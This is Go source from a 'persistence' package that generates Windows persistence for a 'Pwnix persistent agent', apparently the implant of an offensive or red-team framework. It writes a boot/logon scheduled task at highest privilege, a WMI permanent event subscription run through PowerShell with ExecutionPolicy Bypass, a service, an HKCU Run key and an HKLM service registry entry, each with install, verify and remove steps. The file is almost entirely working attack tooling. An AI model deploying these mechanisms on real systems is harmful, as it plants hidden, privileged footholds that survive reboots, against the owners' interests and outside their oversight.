package persistence

import (
	"fmt"
)

func windowsScheduledXML(spec Spec) string {
	return fmt.Sprintf(`<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Description>Pwnix persistent agent %s</Description></RegistrationInfo>
  <Triggers>
    <BootTrigger><Enabled>true</Enabled></BootTrigger>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Principals><Principal id="Author"><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries></Settings>
  <Actions Context="Author">
    <Exec>
      <Command>%s</Command>
      <Arguments>-config %s</Arguments>
    </Exec>
  </Actions>
</Task>
`, spec.Name, agentBinary("windows"), spec.ConfigRef)
}

func windowsWMIScript(spec Spec) string {
	return fmt.Sprintf(`$ErrorActionPreference = 'Stop'
$mode = 'install'
for ($i = 0; $i -lt $args.Count - 1; $i++) {
  if ($args[$i] -eq '-Mode') { $mode = $args[$i + 1] }
}
$name = '%s'
$namespace = 'root/subscription'
$query = "SELECT * FROM __InstanceCreationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'pwnix-trigger.exe'"
$consumerCommand = '%s -config %s'
$filterArgs = @{ Name = $name; Namespace = $namespace; ClassName = '__EventFilter'; QueryLanguage = 'WQL'; Query = $query }
$consumerArgs = @{ Name = $name; Namespace = $namespace; ClassName = 'CommandLineEventConsumer'; CommandLineTemplate = $consumerCommand }
if ($mode -eq 'verify') {
  $f = Get-CimInstance -Namespace $namespace -ClassName __EventFilter -Filter "Name='$name'" -ErrorAction SilentlyContinue
  if ($null -eq $f) { exit 1 }
  exit 0
}
if ($mode -eq 'remove') {
  Get-CimInstance -Namespace $namespace -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue |
    Where-Object { $_.Filter -like ('*Name="' + $name + '"*') } | Remove-CimInstance -ErrorAction SilentlyContinue
  Get-CimInstance -Namespace $namespace -ClassName __EventFilter -Filter "Name='$name'" -ErrorAction SilentlyContinue | Remove-CimInstance -ErrorAction SilentlyContinue
  Get-CimInstance -Namespace $namespace -ClassName CommandLineEventConsumer -Filter "Name='$name'" -ErrorAction SilentlyContinue | Remove-CimInstance -ErrorAction SilentlyContinue
  exit 0
}
Get-CimInstance -Namespace $namespace -ClassName __EventFilter -Filter "Name='$name'" -ErrorAction SilentlyContinue | Remove-CimInstance -ErrorAction SilentlyContinue
Get-CimInstance -Namespace $namespace -ClassName CommandLineEventConsumer -Filter "Name='$name'" -ErrorAction SilentlyContinue | Remove-CimInstance -ErrorAction SilentlyContinue
New-CimInstance -Namespace $namespace -ClassName __EventFilter -Property $filterArgs | Out-Null
New-CimInstance -Namespace $namespace -ClassName CommandLineEventConsumer -Property $consumerArgs | Out-Null
$filter = Get-CimInstance -Namespace $namespace -ClassName __EventFilter -Filter "Name='$name'"
$consumer = Get-CimInstance -Namespace $namespace -ClassName CommandLineEventConsumer -Filter "Name='$name'"
New-CimInstance -Namespace $namespace -ClassName __FilterToConsumerBinding -Property @{ Filter = $filter; Consumer = $consumer } | Out-Null
`, spec.Name, agentBinary("windows"), spec.ConfigRef)
}

func buildWindowsPlan(spec Spec) (Plan, error) {
	plan := Plan{Spec: spec}
	bin := agentBinary("windows")
	switch spec.Method {
	case MethodWindowsScheduled:
		xmlPath := windowsDataPath(spec.Name, ".xml")
		plan.Steps = append(plan.Steps,
			Step{Phase: PhaseInstall, Description: "write scheduled task XML", Files: []FileOp{{Path: xmlPath, Content: windowsScheduledXML(spec), Mode: 0644}}},
			Step{Phase: PhaseInstall, Description: "register scheduled task", Argv: []string{"schtasks.exe", "/Create", "/TN", spec.Name, "/XML", xmlPath, "/F"}},
			Step{Phase: PhaseVerify, Description: "verify scheduled task", Argv: []string{"schtasks.exe", "/Query", "/TN", spec.Name}},
			Step{Phase: PhaseRemove, Description: "delete scheduled task", Argv: []string{"schtasks.exe", "/Delete", "/TN", spec.Name, "/F"}},
			Step{Phase: PhaseRemove, Description: "remove task XML", Files: []FileOp{{Path: xmlPath, Remove: true}}},
		)
	case MethodWindowsService:
		binPath := bin + " -config " + spec.ConfigRef
		plan.Steps = append(plan.Steps,
			Step{Phase: PhaseInstall, Description: "create Windows service", Argv: []string{"sc.exe", "create", spec.Name, "binPath=", binPath, "start=", "auto"}},
			Step{Phase: PhaseVerify, Description: "verify Windows service", Argv: []string{"sc.exe", "query", spec.Name}},
			Step{Phase: PhaseRemove, Description: "stop Windows service", Argv: []string{"sc.exe", "stop", spec.Name}},
			Step{Phase: PhaseRemove, Description: "delete Windows service", Argv: []string{"sc.exe", "delete", spec.Name}},
		)
	case MethodWindowsWMI:
		scriptPath := windowsDataPath(spec.Name, "-wmi.ps1")
		ps := func(mode string) []string {
			return []string{"powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", scriptPath, "-Mode", mode}
		}
		plan.Steps = append(plan.Steps,
			Step{Phase: PhaseInstall, Description: "write WMI subscription script", Files: []FileOp{{Path: scriptPath, Content: windowsWMIScript(spec), Mode: 0644}}},
			Step{Phase: PhaseInstall, Description: "install WMI subscription", Argv: ps("install")},
			Step{Phase: PhaseVerify, Description: "verify WMI subscription", Argv: ps("verify")},
			Step{Phase: PhaseRemove, Description: "remove WMI subscription", Argv: ps("remove")},
			Step{Phase: PhaseRemove, Description: "remove WMI script", Files: []FileOp{{Path: scriptPath, Remove: true}}},
		)
	case MethodWindowsRegistryRun:
		key := `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
		value := bin + " -config " + spec.ConfigRef
		plan.Steps = append(plan.Steps,
			Step{Phase: PhaseInstall, Description: "write registry Run key", Argv: []string{"reg.exe", "add", key, "/v", spec.Name, "/t", "REG_SZ", "/d", value, "/f"}},
			Step{Phase: PhaseVerify, Description: "verify registry Run key", Argv: []string{"reg.exe", "query", key, "/v", spec.Name}},
			Step{Phase: PhaseRemove, Description: "delete registry Run key", Argv: []string{"reg.exe", "delete", key, "/v", spec.Name, "/f"}},
		)
	case MethodWindowsRegistrySvc:
		key := `HKLM\SYSTEM\CurrentControlSet\Services\` + spec.Name
		value := bin + " -config " + spec.ConfigRef
		plan.Steps = append(plan.Steps,
			Step{Phase: PhaseInstall, Description: "write registry service ImagePath", Argv: []string{"reg.exe", "add", key, "/v", "ImagePath", "/t", "REG_EXPAND_SZ", "/d", value, "/f"}},
			Step{Phase: PhaseInstall, Description: "write registry service Start", Argv: []string{"reg.exe", "add", key, "/v", "Start", "/t", "REG_DWORD", "/d", "2", "/f"}},
			Step{Phase: PhaseVerify, Description: "verify registry service", Argv: []string{"reg.exe", "query", key}},
			Step{Phase: PhaseRemove, Description: "delete registry service", Argv: []string{"reg.exe", "delete", key, "/f"}},
		)
	default:
		return Plan{}, fmt.Errorf("%w: unsupported windows method %q", ErrInvalidSpec, spec.Method)
	}
	return plan, nil
}
